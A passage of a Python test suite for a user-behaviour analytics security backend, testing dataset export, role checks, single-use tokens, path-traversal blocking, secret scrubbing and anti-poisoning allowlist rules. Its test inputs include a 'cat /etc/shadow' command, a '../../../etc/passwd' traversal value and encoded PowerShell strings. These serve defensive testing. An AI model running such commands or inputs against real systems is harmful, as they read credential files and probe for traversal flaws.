                    total_events=12, ssh_logon_count=1, sudo_exec_count=0, failed_auth_count=0,
                    off_hours_events=0, is_weekend=0, avg_hour=10.5, unique_commands=5,
                    unique_targets=3, shell_recon_count=0, sensitive_file_access_count=0,
                    archive_transfer_count=0, unseen_source_ip_count=0, persistence_or_account_mod_count=0,
                    exec_from_temp_or_obfuscated_count=0, unseen_command_count=0,
                ).model_dump()
                pred = engine.evaluate_linux_profiling(feats, prof)
                save_evaluation_record(
                    evaluation_id=f"eval-lin-norm-{day_idx}",
                    agent_id=aid, user_id=uid, profile_baseline=prof, host=aid, os_type="linux",
                    window_start=ws, window_end=we, features_dict=feats, pred_result=pred,
                    forensic_dict={"sample_command_lines": ["git status"], "triggered_wazuh_rules": ["80792"]},
                    baseline_state_at_eval="PROFILING", is_quarantined=False, db_path=tmp_db,
                )

            lin_atk_feats = LinuxFeaturesInput(
                total_events=22, ssh_logon_count=1, sudo_exec_count=3, failed_auth_count=0,
                off_hours_events=0, is_weekend=0, avg_hour=14.0, unique_commands=10,
                unique_targets=6, shell_recon_count=4, sensitive_file_access_count=2,
                archive_transfer_count=0, unseen_source_ip_count=0, persistence_or_account_mod_count=0,
                exec_from_temp_or_obfuscated_count=1, unseen_command_count=3,
            ).model_dump()
            lin_atk_fe = {"sample_command_lines": ["cat /etc/shadow"], "triggered_wazuh_rules": ["80792"]}
            lin_atk_pred = engine.evaluate_linux_profiling(lin_atk_feats, "Linux_Standard_User", mitre_techniques=[{"technique_id": "T1003.008"}])
            save_evaluation_record(
                evaluation_id="eval-lin-atk-01",
                agent_id="LIN-AZURE-01", user_id="lin_user01", profile_baseline="Linux_Standard_User", host="LIN-AZURE-01", os_type="linux",
                window_start="2026-12-18T02:00:00+08:00", window_end="2026-12-18T03:00:00+08:00",
                features_dict=lin_atk_feats, pred_result=lin_atk_pred, forensic_dict=lin_atk_fe,
                baseline_state_at_eval="PROFILING", is_quarantined=True, db_path=tmp_db,
            )
            with get_connection(tmp_db) as conn:
                conn.execute("UPDATE telemetry_evaluations SET triage_status = 'CONFIRMED_TRUE' WHERE evaluation_id = 'eval-lin-atk-01';")
                conn.commit()

            save_evaluation_record(
                evaluation_id="eval-lin-unauth-01",
                agent_id="LIN-AZURE-01", user_id="__unauthenticated_ssh__", profile_baseline="Linux_Standard_User", host="LIN-AZURE-01", os_type="linux",
                window_start="2026-12-18T04:00:00+08:00", window_end="2026-12-18T05:00:00+08:00",
                features_dict=lin_atk_feats, pred_result=lin_atk_pred, forensic_dict=lin_atk_fe,
                baseline_state_at_eval="NEW", is_quarantined=True, db_path=tmp_db,
            )
            # 1 baris schema mismatch (os_type=linux namun payload fitur 16F legacy)
            win16_feats = WindowsFeaturesInput(
                total_events=8, logon_count=2, privileged_logon_count=0, failed_count=0,
                off_hours_events=0, is_weekend=0, avg_hour=10.0, unique_targets=3,
                unique_processes=4, admin_action_count=0, doc_action_count=2, calc_count=1, creative_count=1,
            ).model_dump()
            win16_pred = engine.evaluate_single(win16_feats, "General_Staff", False, os_type="windows")
            save_evaluation_record(
                evaluation_id="eval-lin-mismatch-16f",
                agent_id="LIN-AZURE-01", user_id="lin_user01", profile_baseline="Linux_Standard_User", host="LIN-AZURE-01", os_type="linux",
                window_start="2026-12-18T05:00:00+08:00", window_end="2026-12-18T06:00:00+08:00",
                features_dict=win16_feats, pred_result=win16_pred,
                forensic_dict={"sample_command_lines": ["legacy"], "triggered_wazuh_rules": []},
                baseline_state_at_eval="PROFILING", is_quarantined=False, db_path=tmp_db,
            )

            # Isi Windows v3.0 18F (10 clean + 1 CONFIRMED_COMPROMISE + 1 __unauthenticated_win__ + 1 non-seed 16F)
            for day_idx in range(10):
                w_feats = WindowsV3FeaturesInput(
                    total_events=14, logon_count=1, privileged_logon_count=0, failed_logon_count=0,
                    off_hours_events=0, is_weekend=0, avg_hour=11.0, unique_processes=6,
                    unique_targets=3, recon_or_admin_cmd_count=0, object_access_denied_count=0,
                    archive_or_nonbrowser_net_count=0, remote_or_explicit_logon_count=0,
                    persistence_or_account_mod_count=0, encoded_or_lolbin_count=0, unseen_process_count=0,
                ).model_dump()
                w_pred = engine.evaluate_windows_v3_profiling(w_feats, "General_Staff")
                save_evaluation_record(
                    evaluation_id=f"eval-win3-norm-{day_idx}",
                    agent_id="WIN-NEW-03", user_id="user_02", profile_baseline="General_Staff", host="WIN-NEW-03", os_type="windows",
                    window_start=f"2026-12-{8 + day_idx:02d}T10:00:00+08:00", window_end=f"2026-12-{8 + day_idx:02d}T11:00:00+08:00",
                    features_dict=w_feats, pred_result=w_pred,
                    forensic_dict={"sample_command_lines": ["soffice.com --password TopSecretPass123"], "triggered_wazuh_rules": ["67027"]},
                    baseline_state_at_eval="PROFILING", is_quarantined=False, db_path=tmp_db,
                )

            w_atk_feats = WindowsV3FeaturesInput(
                total_events=25, logon_count=1, privileged_logon_count=0, failed_logon_count=0,
                off_hours_events=0, is_weekend=0, avg_hour=15.0, unique_processes=10,
                unique_targets=7, recon_or_admin_cmd_count=4, object_access_denied_count=2,
                archive_or_nonbrowser_net_count=1, remote_or_explicit_logon_count=0,
                persistence_or_account_mod_count=1, encoded_or_lolbin_count=1, unseen_process_count=3,
            ).model_dump()
            w_atk_pred = engine.evaluate_windows_v3_profiling(w_atk_feats, "General_Staff", mitre_techniques=[{"technique_id": "T1059.001"}])
            save_evaluation_record(
                evaluation_id="eval-win3-atk-comp",
                agent_id="WIN-NEW-03", user_id="user_02", profile_baseline="General_Staff", host="WIN-NEW-03", os_type="windows",
                window_start="2026-12-18T11:00:00+08:00", window_end="2026-12-18T12:00:00+08:00",
                features_dict=w_atk_feats, pred_result=w_atk_pred,
                forensic_dict={"sample_command_lines": ["powershell -enc AAAA"], "triggered_wazuh_rules": ["92032"]},
                baseline_state_at_eval="PROFILING", is_quarantined=True, db_path=tmp_db,
            )
            with get_connection(tmp_db) as conn:
                conn.execute("UPDATE telemetry_evaluations SET triage_status = 'CONFIRMED_COMPROMISE' WHERE evaluation_id = 'eval-win3-atk-comp';")
                conn.commit()
            save_evaluation_record(
                evaluation_id="eval-win3-unauth",
                agent_id="WIN-NEW-03", user_id="__unauthenticated_win__", profile_baseline="General_Staff", host="WIN-NEW-03", os_type="windows",
                window_start="2026-12-18T12:00:00+08:00", window_end="2026-12-18T13:00:00+08:00",
                features_dict=w_atk_feats, pred_result=w_atk_pred,
                forensic_dict={"sample_command_lines": ["EID 4625 Failed Logon"], "triggered_wazuh_rules": ["60122"]},
                baseline_state_at_eval="NEW", is_quarantined=True, db_path=tmp_db,
            )
            save_evaluation_record(
                evaluation_id="eval-win-nonseed-16f",
                agent_id="WIN-NEW-03", user_id="user_01", profile_baseline="General_Staff", host="WIN-NEW-03", os_type="windows",
                window_start="2026-12-18T13:00:00+08:00", window_end="2026-12-18T14:00:00+08:00",
                features_dict=win16_feats, pred_result=win16_pred,
                forensic_dict={"sample_command_lines": ["calc.exe"], "triggered_wazuh_rules": []},
                baseline_state_at_eval="PROFILING", is_quarantined=False, db_path=tmp_db,
            )

            with TestClient(_main_mod.app) as client:
                seed_accts = {a["role"]: a for a in get_default_seed_accounts()}

                def _login(role_name: str) -> Dict[str, str]:
                    acc = seed_accts[role_name]
                    portal_mode = "deploy" if role_name == "deploy_operator" else "soc"
                    r = client.post(
                        "/api/v1/auth/login",
                        json={"username": acc["username"], "password": acc["password"], "portal": portal_mode},
                    )
                    assert r.status_code == 200, f"Login {role_name} gagal: {r.status_code} {r.text}"
                    tok = r.json()["access_token"]
                    return {"Authorization": f"Bearer {tok}"}

                h_admin = _login("super_admin")
                h_analyst = _login("soc_analyst")
                h_deployer = _login("deploy_operator")

                # DS-02: Export ML Linux ZIP + SHA256 + cutoff 70/30 + CORS Expose Headers
                r_zip = client.get(
                    "/api/v1/datasets/export-ml?os_type=linux&format=zip",
                    headers={**h_admin, "Origin": "https://ueba-soc.example.com"},
                )
                expose_hdr = str(r_zip.headers.get("access-control-expose-headers") or "").lower()
                disp_hdr = str(r_zip.headers.get("content-disposition") or "")
                zf = _zipfile.ZipFile(_io.BytesIO(r_zip.content))
                z_names = zf.namelist()
                man = json.loads(zf.read("dataset_manifest.json").decode("utf-8"))
                csv_bytes = zf.read(man["csv_filename"])
                sha_ok = _hashlib.sha256(csv_bytes).hexdigest() == man["csv_sha256"]
                csv_rows = list(_csv.DictReader(_io.StringIO(csv_bytes.decode("utf-8-sig"))))
                cutoff = man["cutoff_timestamp_70_30"]
                train_cnt = sum(1 for row in csv_rows if row["suggested_split_role"] == "normal_train")
                test_cnt = sum(1 for row in csv_rows if row["suggested_split_role"] == "normal_test")
                no_leakage = all(
                    (row["window_start"] < cutoff if row["suggested_split_role"] == "normal_train" else row["window_start"] >= cutoff)
                    for row in csv_rows
                    if row["suggested_split_role"] in {"normal_train", "normal_test"}
                )
                ds02_ok = (
                    r_zip.status_code == 200
                    and "content-disposition" in expose_hdr
                    and "attachment;" in disp_hdr
                    and len(z_names) == 3
                    and "COLAB_QUICKSTART.txt" in z_names
                    and sha_ok
                    and len(man["feature_columns"]) == 18
                    and len(csv_rows) == 11
                    and man["skipped_schema_mismatch_count"] == 1
                    and man["excluded_unauthenticated_count"] == 1
                    and train_cnt == 7
                    and test_cnt == 3
                    and no_leakage
                    and "raw_cli_redacted" not in (csv_rows[0].keys() if csv_rows else {})
                )
                checks.append((
                    "DS-02_zero_ram_zip_manifest_cutoff_cors",
                    ds02_ok,
                    f"status={r_zip.status_code} rows={len(csv_rows)} split={train_cnt}/{test_cnt} sha_ok={sha_ok} expose={expose_hdr!r}",
                ))

                # DS-03: RBAC super_admin Only (soc_analyst & deploy_operator -> 403)
                rbac_targets = [
                    ("GET", "/api/v1/datasets/export-ml?os_type=linux", None),
                    ("GET", "/api/v1/datasets/export-manifest?os_type=linux", None),
                    ("GET", "/api/v1/datasets/raw-backups", None),
                    ("POST", "/api/v1/datasets/raw-backups/download-ticket", {"rel_path": "SHA256SUMS.txt"}),
                    ("GET", "/api/v1/datasets/raw-backups/download?rel_path=SHA256SUMS.txt", None),
                    ("POST", "/api/v1/datasets/colab-pull-token", {"os_type": "linux", "format": "zip"}),
                ]
                rbac_codes = []
                for meth, url, jbody in rbac_targets:
                    for hdr in (h_analyst, h_deployer):
                        resp = client.get(url, headers=hdr) if meth == "GET" else client.post(url, headers=hdr, json=jbody)
                        rbac_codes.append(resp.status_code)
                ds03_ok = bool(rbac_codes) and all(c == 403 for c in rbac_codes)
                checks.append(("DS-03_rbac_super_admin_only", ds03_ok, f"tested={len(rbac_codes)} all_403={ds03_ok}"))

                # DS-04: Anti Path-Traversal, Extension Whitelist, asyncio.Lock 429 & Non-Blocking Evaluate
                r_list = client.get("/api/v1/datasets/raw-backups", headers=h_admin)
                listed_rels = [f["rel_path"] for f in r_list.json().get("files", [])]
                r_trav1 = client.get("/api/v1/datasets/raw-backups/download?rel_path=../../../etc/passwd", headers=h_admin)
                r_trav2 = client.post("/api/v1/datasets/raw-backups/download-ticket", headers=h_admin, json={"rel_path": "disallowed.py"})
                r_tkt = client.post("/api/v1/datasets/raw-backups/download-ticket", headers=h_admin, json={"rel_path": "wazuh_archives/2026/Dec/ossec-archive-18.json.gz"})
                tkt_tok = r_tkt.json().get("token", "")
                r_dl_ok = client.get(f"/api/v1/datasets/raw-backups/download?ott={tkt_tok}")
                r_dl_replay = client.get(f"/api/v1/datasets/raw-backups/download?ott={tkt_tok}")

                # Simulasikan lock sedang dipegang unduhan aktif -> request ke-2 dapat 429, /detect/evaluate tetap 200 OK
                assert client.portal is not None
                client.portal.call(RAW_DOWNLOAD_LOCK.acquire)
                try:
                    r_429 = client.get("/api/v1/datasets/raw-backups/download?rel_path=SHA256SUMS.txt", headers=h_admin)
                    r_eval_fast = client.post(
                        "/api/v1/detect/evaluate",
                        headers=h_admin,
                        json={
                            "agent_id": "LIN-AZURE-01",
                            "os_type": "linux",
                            "user_id": "lin_user01",
                            "window_start": "2026-12-18T15:00:00+08:00",
                            "window_end": "2026-12-18T16:00:00+08:00",
                            "features": LinuxFeaturesInput(
                                total_events=8, ssh_logon_count=1, sudo_exec_count=0, failed_auth_count=0,
                                off_hours_events=0, is_weekend=0, avg_hour=15.2, unique_commands=4,
                                unique_targets=2, shell_recon_count=0, sensitive_file_access_count=0,
                                archive_transfer_count=0, unseen_source_ip_count=0, persistence_or_account_mod_count=0,
                                exec_from_temp_or_obfuscated_count=0, unseen_command_count=0,
                            ).model_dump(),
                            "trigger_alert": False,
                            "enable_llm_explainer": False,
                        },
                    )
                finally:
                    client.portal.call(RAW_DOWNLOAD_LOCK.release)

                ds04_ok = (
                    r_list.status_code == 200
                    and "disallowed.py" not in listed_rels
                    and "SHA256SUMS.txt" in listed_rels
                    and r_trav1.status_code in {400, 403}
                    and r_trav2.status_code in {400, 403}
                    and r_tkt.status_code == 200
                    and r_dl_ok.status_code == 200
                    and r_dl_ok.content == raw_arch_sample
                    and r_dl_replay.status_code in {401, 410}
                    and r_429.status_code == 429
                    and r_429.headers.get("retry-after") == "15"
                    and r_eval_fast.status_code == 200
                )
                checks.append((
                    "DS-04_traversal_whitelist_lock_nonblocking",
                    ds04_ok,
                    f"trav=({r_trav1.status_code},{r_trav2.status_code}) dl={r_dl_ok.status_code} replay={r_dl_replay.status_code} lock429={r_429.status_code} eval={r_eval_fast.status_code}",
                ))

                # DS-05: Jalur C OTT & Isolasi ml_ott_store vs deploy_token_store & purpose mismatch
                r_pull_tkt = client.post(
                    "/api/v1/datasets/colab-pull-token",
                    headers=h_admin,
                    json={"os_type": "linux", "format": "zip", "ttl_minutes": 10},
                )
                pull_tok = r_pull_tkt.json().get("token", "")
                r_boot_cross = client.get(f"/api/v1/agents/bootstrap/{pull_tok}")
                r_tkt_raw = client.post("/api/v1/datasets/raw-backups/download-ticket", headers=h_admin, json={"rel_path": "SHA256SUMS.txt"})
                raw_only_tok = r_tkt_raw.json().get("token", "")
                r_purpose_mismatch = client.get(f"/api/v1/datasets/export-ml?ott={raw_only_tok}")
                r_pull_1 = client.get(f"/api/v1/datasets/export-ml?ott={pull_tok}")
                r_pull_2 = client.get(f"/api/v1/datasets/export-ml?ott={pull_tok}")
                ds05_ok = (
                    r_pull_tkt.status_code == 200
                    and pull_tok.startswith("ott_ml_")
                    and r_boot_cross.status_code in {401, 403, 404}
                    and r_purpose_mismatch.status_code == 403
                    and r_pull_1.status_code == 200
                    and _zipfile.ZipFile(_io.BytesIO(r_pull_1.content)).testzip() is None
                    and r_pull_2.status_code in {401, 410}
                )
                checks.append((
                    "DS-05_ott_isolation_and_single_use",
                    ds05_ok,
                    f"boot={r_boot_cross.status_code} mismatch={r_purpose_mismatch.status_code} pull1={r_pull_1.status_code} pull2={r_pull_2.status_code}",
                ))

                # DS-07: Integritas Skema Windows v3.0 18F vs 16F (termasuk include_seed=true), Exclude __unauthenticated_*, & CONFIRMED_COMPROMISE + CLI scrub
                r_man_w3_noseed = client.get("/api/v1/datasets/export-manifest?os_type=windows_v3", headers=h_admin)
                w3_man_noseed = r_man_w3_noseed.json()
                r_man_w3 = client.get("/api/v1/datasets/export-manifest?os_type=windows_v3&include_seed=true", headers=h_admin)
                w3_man = r_man_w3.json()
                r_csv_w3 = client.get(
                    "/api/v1/datasets/export-ml?os_type=windows_v3&include_seed=true&include_raw_cli=true&format=csv",
                    headers=h_admin,
                )
                w3_rows = list(_csv.DictReader(_io.StringIO(r_csv_w3.content.decode("utf-8-sig"))))
                comp_rows = [row for row in w3_rows if row["evaluation_id"] == "eval-win3-atk-comp"]
                cli_scrubbed = all("TopSecretPass123" not in row.get("raw_cli_redacted", "") for row in w3_rows)
                with get_connection(tmp_db) as conn:
                    audit_actions = {
                        str(ar["action"])
                        for ar in conn.execute("SELECT DISTINCT action FROM system_audit_logs;").fetchall()
                    }
                ds07_ok = (
                    r_man_w3_noseed.status_code == 200
                    and w3_man_noseed["row_count_total"] == 11
                    and w3_man_noseed["skipped_schema_mismatch_count"] == 1
                    and r_man_w3.status_code == 200
                    and w3_man["row_count_total"] == 11
                    and w3_man["skipped_schema_mismatch_count"] == 76
                    and w3_man["excluded_unauthenticated_count"] == 1
                    and len(w3_rows) == 11
                    and all(row["user_id"] != "__unauthenticated_win__" for row in w3_rows)
                    and len(comp_rows) == 1
                    and comp_rows[0]["label_hint"] == "1"
                    and comp_rows[0]["is_verified_by_analyst"] == "1"
                    and comp_rows[0]["suggested_split_role"] == "review_attack_split"
                    and cli_scrubbed
                    and {"DATASET_EXPORT_ML", "RAW_BACKUP_TICKET", "RAW_BACKUP_DOWNLOAD", "COLAB_PULL_TOKEN_CREATE"}.issubset(audit_actions)
                )
                checks.append((
                    "DS-07_schema_18f_vs_16f_unauth_and_compromise_label",
                    ds07_ok,
                    f"rows={len(w3_rows)} skipped_noseed={w3_man_noseed['skipped_schema_mismatch_count']} skipped_with_seed={w3_man['skipped_schema_mismatch_count']} excl_unauth={w3_man['excluded_unauthenticated_count']} comp_lbl={comp_rows[0]['label_hint'] if comp_rows else None}",
                ))
        finally:
            if RAW_DOWNLOAD_LOCK.locked():
                RAW_DOWNLOAD_LOCK.release()
            ml_ott_store._tokens.clear()
            _main_mod.DB_PATH = old_main_db
            _db_mod.DB_PATH = old_db_mod_db
            if old_backup_env is None:
                _os.environ.pop("UEBA_BACKUP_DIR", None)
            else:
                _os.environ["UEBA_BACKUP_DIR"] = old_backup_env
            if old_log_env is None:
                _os.environ.pop("UEBA_BACKUP_LOG", None)
            else:
                _os.environ["UEBA_BACKUP_LOG"] = old_log_env

    return checks


def run_approve_learn_suite_d_checks(engine: UEBAInferenceEngine) -> List[Tuple[str, bool, str]]:
    """Suite D (AL-01 s/d AL-08): Approve & Learn, Scoped Allowlist, RBAC, Collector Sync ETag/304, & Anti-Poisoning."""
    import io as _io
    import urllib.error as _uerr
    import urllib.request as _ureq
    from fastapi.testclient import TestClient
    import backend.database as _db_mod
    import backend.main as _main_mod
    from backend.auth_service import get_default_seed_accounts
    from backend.database import (
        create_service_api_key,
        delete_agent_safely,
        reset_to_baseline,
    )

    checks: List[Tuple[str, bool, str]] = []
    old_main_db = _main_mod.DB_PATH
    old_db_mod_db = _db_mod.DB_PATH

    class _FakeResp:
        def __init__(self, content: bytes, headers: Dict[str, str], status: int = 200) -> None:
            self._content = content
            self.headers = headers
            self.status = status

        def read(self) -> bytes:
            return self._content

        def __enter__(self) -> "_FakeResp":
            return self

        def __exit__(self, *args: Any) -> bool:
            return False

    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmpdir:
        tmp_root = Path(tmpdir)
        tmp_db = tmp_root / "test_suite_d.db"
        collector_state = tmp_root / "collector_state_d.json"

        _main_mod.DB_PATH = tmp_db
        _db_mod.DB_PATH = tmp_db

        try:
            init_db(tmp_db)
            ensure_seeded(engine, db_path=tmp_db)
            upsert_agent("WIN-NEW-03", os_type="windows", db_path=tmp_db)

            svc_created = create_service_api_key("collector-suite-d", "collector_ingest", "admin_soc", db_path=tmp_db)
            svc_key = svc_created["plaintext_key"]

            with TestClient(_main_mod.app) as client:
                seed_accts = {a["role"]: a for a in get_default_seed_accounts()}

                def _login(role_name: str) -> Tuple[Dict[str, str], str]:
                    acc = seed_accts[role_name]
                    portal_mode = "deploy" if role_name == "deploy_operator" else "soc"
                    r = client.post(
                        "/api/v1/auth/login",
                        json={"username": acc["username"], "password": acc["password"], "portal": portal_mode},
                    )
                    assert r.status_code == 200, f"Login {role_name} gagal: {r.status_code} {r.text}"
                    return {"Authorization": f"Bearer {r.json()['access_token']}"}, acc["username"]

                h_admin, admin_user = _login("super_admin")
                h_analyst, analyst_user = _login("soc_analyst")
                h_deployer, _ = _login("deploy_operator")
                h_svc = {"X-API-Key": svc_key}

                # Setup payload dasar event FP NOTICE user_02 (0 Hard MITRE, jendela sudah tutup, jam kerja 10:00 WITA)
                def _fp_notice_payload(ws: str, we: str) -> Dict[str, Any]:
                    return {
                        "window_start": ws,
                        "window_end": we,
                        "agent_id": "WIN-NEW-03",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "user_id": "user_02",
                        "profile_baseline": "General_Staff",
                        "host": "WIN-NEW-03",
                        "features": {
                            "total_events": 14,
                            "logon_count": 1,
                            "privileged_logon_count": 0,
                            "failed_logon_count": 0,
                            "off_hours_events": 0,
                            "is_weekend": 0,
                            "avg_hour": 10.25,
                            "unique_processes": 5,
                            "unique_targets": 2,
                            "recon_or_admin_cmd_count": 0,
                            "object_access_denied_count": 0,
                            "archive_or_nonbrowser_net_count": 1,
                            "remote_or_explicit_logon_count": 0,
                            "persistence_or_account_mod_count": 0,
                            "encoded_or_lolbin_count": 0,
                            "unseen_process_count": 6,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": [
                                '"C:\\Program Files\\LibreOffice\\program\\soffice.com" --headless --convert-to pdf --outdir C:\\UEBA-Lab\\Personal\\user_02 C:\\UEBA-Lab\\Personal\\user_02\\report.docx'
                            ],
                            "triggered_wazuh_rules": ["67027"],
                            "observed_processes": ["soffice.com"],
                            "observed_targets": ["C:\\UEBA-Lab\\Personal\\user_02\\report.docx"],
                            "parent_child_pairs": ["explorer.exe->soffice.com"],
                        },
                        "trigger_alert": True,
                        "enable_llm_explainer": False,
                    }

                r_eval_1 = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json=_fp_notice_payload("2026-12-17T10:00:00+08:00", "2026-12-17T11:00:00+08:00"),
                )
                d_eval_1 = r_eval_1.json()
                eval_id_1 = d_eval_1["evaluation_id"]

                # AL-01: Approve & Learn pada event NOTICE (tanpa alert_id) + re-evaluasi pola identik -> NORMAL ALLOWLIST_LEARNED
                r_al_1 = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Konversi PDF dokumen rutin user_02 dengan LibreOffice pada jam kerja terverifikasi sah.",
                        "rule_scope": "entity_only",
                        "ttl_days": 30,
                        "release_quarantine": True,
                        "bind_time_context": True,
                        "reviewed_by": "spoofed_client_actor",
                        "match_criteria": {
                            "agent_id": "WIN-NEW-03",
                            "user_id": "user_02",
                            "process_name": "soffice.com",
                            "target_path_prefix": "C:\\UEBA-Lab\\Personal\\user_02\\",
                            "time_context": "late_night",  # sengaja palsu; wajib diturunkan deterministik -> business_hours
                        },
                        "learn_to_entity_profile": {"processes": ["soffice.com"], "source_ips": []},
                    },
                )
                d_al_1 = r_al_1.json()
                rule_id_1 = (d_al_1.get("rule") or {}).get("rule_id", "")

                r_eval_2 = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json=_fp_notice_payload("2026-12-17T11:00:00+08:00", "2026-12-17T12:00:00+08:00"),
                )
                d_eval_2 = r_eval_2.json()
                r_rules_after_hit = client.get("/api/v1/policies/allowlist?agent_id=WIN-NEW-03&user_id=user_02", headers=h_analyst).json()
                hit_rule_1 = next((x for x in r_rules_after_hit.get("rules", []) if x["rule_id"] == rule_id_1), {})

                al01_ok = (
                    r_eval_1.status_code == 200
                    and d_eval_1["model_predictions"]["hybrid_ensemble"]["severity"] == "NOTICE"
                    and r_al_1.status_code == 200
                    and d_al_1.get("quarantine_released") is True
                    and d_al_1.get("rule", {}).get("match_criteria", {}).get("time_context") == "business_hours"
                    and r_eval_2.status_code == 200
                    and d_eval_2["model_predictions"]["hybrid_ensemble"]["severity"] == "NORMAL"
                    and float(d_eval_2["model_predictions"]["hybrid_ensemble"]["combined_risk_score"]) < 45.0
                    and d_eval_2["baseline_lifecycle"]["quarantined_this_window"] is False
                    and d_eval_2["context_flags"].get("allowlist_learned") is True
                    and d_eval_2["context_flags"].get("matched_allowlist_rule_id") == rule_id_1
                    and float(d_eval_2["context_flags"].get("pre_allowlist_score") or 0.0) >= 65.0
                    and int(hit_rule_1.get("hit_count", 0)) == 1
                )
                checks.append((
                    "AL-01_approve_notice_and_dampen_next_window",
                    al01_ok,
                    f"post={r_al_1.status_code} tc={d_al_1.get('rule',{}).get('match_criteria',{}).get('time_context')} next_sev={d_eval_2['model_predictions']['hybrid_ensemble']['severity']} next_score={d_eval_2['model_predictions']['hybrid_ensemble']['combined_risk_score']} pre={d_eval_2['context_flags'].get('pre_allowlist_score')} hit={hit_rule_1.get('hit_count')}",
                ))

                # AL-02: Penolakan keras (400) untuk event Hard MITRE T1059.001
                r_atk = client.post(
                    "/api/v1/detect/evaluate",
                    headers=h_svc,
                    json={
                        "window_start": "2026-12-17T12:00:00+08:00",
                        "window_end": "2026-12-17T13:00:00+08:00",
                        "agent_id": "WIN-NEW-03",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "user_id": "user_02",
                        "profile_baseline": "General_Staff",
                        "host": "WIN-NEW-03",
                        "features": {
                            "total_events": 20, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 12.2, "unique_processes": 6,
                            "unique_targets": 4, "recon_or_admin_cmd_count": 2, "object_access_denied_count": 1,
                            "archive_or_nonbrowser_net_count": 1, "remote_or_explicit_logon_count": 0,
                            "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 1, "unseen_process_count": 2,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": ["powershell.exe -enc SQBFAFgA", "EID 4663 Restricted access"],
                            "triggered_wazuh_rules": ["92032", "60109"],
                            "observed_processes": ["powershell.exe"],
                            "observed_targets": ["C:\\UEBA-Lab\\Restricted\\payroll.xlsx"],
                        },
                        "trigger_alert": False,
                    },
                )
                atk_eval_id = r_atk.json()["evaluation_id"]
                before_cnt = client.get("/api/v1/policies/allowlist", headers=h_admin).json()["total"]
                r_al_2 = client.post(
                    f"/api/v1/events/{atk_eval_id}/approve-and-learn",
                    headers=h_admin,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Mencoba mem-bypass aturan hard MITRE encoded powershell dan folder restricted.",
                        "rule_scope": "entity_only",
                        "ttl_days": 30,
                        "match_criteria": {
                            "agent_id": "WIN-NEW-03",
                            "user_id": "user_02",
                            "command_pattern": "SQBFAFgA",
                        },
                    },
                )
                after_cnt = client.get("/api/v1/policies/allowlist", headers=h_admin).json()["total"]
                checks.append((
                    "AL-02_hard_mitre_guard_blocks_400",
                    r_al_2.status_code == 400 and after_cnt == before_cnt,
                    f"status={r_al_2.status_code} rules={before_cnt}->{after_cnt}",
                ))

                # AL-03: Penolakan Pydantic (<3 atribut, wildcard '*', shell polos, root path C:\)
                r_3_lt3 = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Validasi kurang dari tiga atribut spesifik tanpa proses atau target.",
                        "match_criteria": {"agent_id": "WIN-NEW-03", "user_id": "user_02"},
                    },
                )
                r_3_wc = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Validasi wildcard dilarang pada atribut process_name.",
                        "match_criteria": {"agent_id": "WIN-NEW-03", "user_id": "user_02", "process_name": "*.exe"},
                    },
                )
                r_3_bare = client.post(
                    f"/api/v1/events/{eval_id_1}/approve-and-learn",
                    headers=h_analyst,
                    json={
                        "triage_status": "FALSE_POSITIVE",
                        "analyst_notes": "Validasi shell polos cmd.exe atau root path C:\\ harus ditolak.",
                        "match_criteria": {
                            "agent_id": "WIN-NEW-03",
                            "user_id": "user_02",
                            "process_name": "cmd.exe",
                            "target_path_prefix": "C:\\",
                        },
                    },
                )
                al03_ok = r_3_lt3.status_code == 422 and r_3_wc.status_code == 422 and r_3_bare.status_code == 422
                checks.append((
                    "AL-03_anti_wildcard_min3_validation_422",
                    al03_ok,
                    f"lt3={r_3_lt3.status_code} wc={r_3_wc.status_code} bare_root={r_3_bare.status_code}",
                ))

                # AL-04 & AL-08b: Sync collector (observed_known vs server_learned), ETag / 304, & 1-Click Rollback bersih total
                collector = CrossOSCollector(
                    state_path=collector_state,
                    api_url="http://testserver",
                    api_key=svc_key,
                )
                orig_urlopen = _ureq.urlopen

                def _mock_urlopen(req, timeout=15):
                    url = req.full_url if hasattr(req, "full_url") else str(req)
                    path = "/" + url.split("://", 1)[1].split("/", 1)[1]
                    hdrs = dict(req.header_items()) if hasattr(req, "header_items") else {}
                    method = req.get_method() if hasattr(req, "get_method") else "GET"
                    r = client.request(method, path, headers=hdrs, data=getattr(req, "data", None))
                    if r.status_code >= 400 or r.status_code == 304:
                        raise _uerr.HTTPError(url, r.status_code, r.reason_phrase, r.headers, _io.BytesIO(r.content))
                    return _FakeResp(r.content, dict(r.headers), status=r.status_code)

                _ureq.urlopen = _mock_urlopen
                try:
                    sync1 = collector.sync_learned_profiles(force=True)
                    prof_pre = collector._get_entity_profile("WIN-NEW-03::windows::user_02", "windows")
                    sync304 = collector.sync_learned_profiles(force=True)
                    prof_pre["windows_processed"] = 1

                    # Simulasikan window bersih yang memakai soffice.com (berkat server_learned, tidak boleh masuk observed_known)
                    sim_bucket = collector._get_bucket(
                        "WIN-NEW-03", "windows", "user_02",
                        datetime(2026, 12, 17, 15, 10, tzinfo=WITA_TZ),
                    )
                    sim_bucket.commands_or_procs.append("soffice.com")
                    sim_bucket.total_events = 5
                    sim_payload, new_vocab = collector.build_evaluate_payload(sim_bucket)
                    collector._update_entity_profile_after_finalize(sim_bucket, new_vocab, is_clean=True)
                    collector.open_buckets.clear()

                    # Rollback 1-Klik
                    r_rb = client.post(
                        f"/api/v1/policies/allowlist/{rule_id_1}/rollback",
                        headers=h_analyst,
                        json={"reason": "Uji rollback AL-04 agar kembali ke deteksi awal."},
                    )
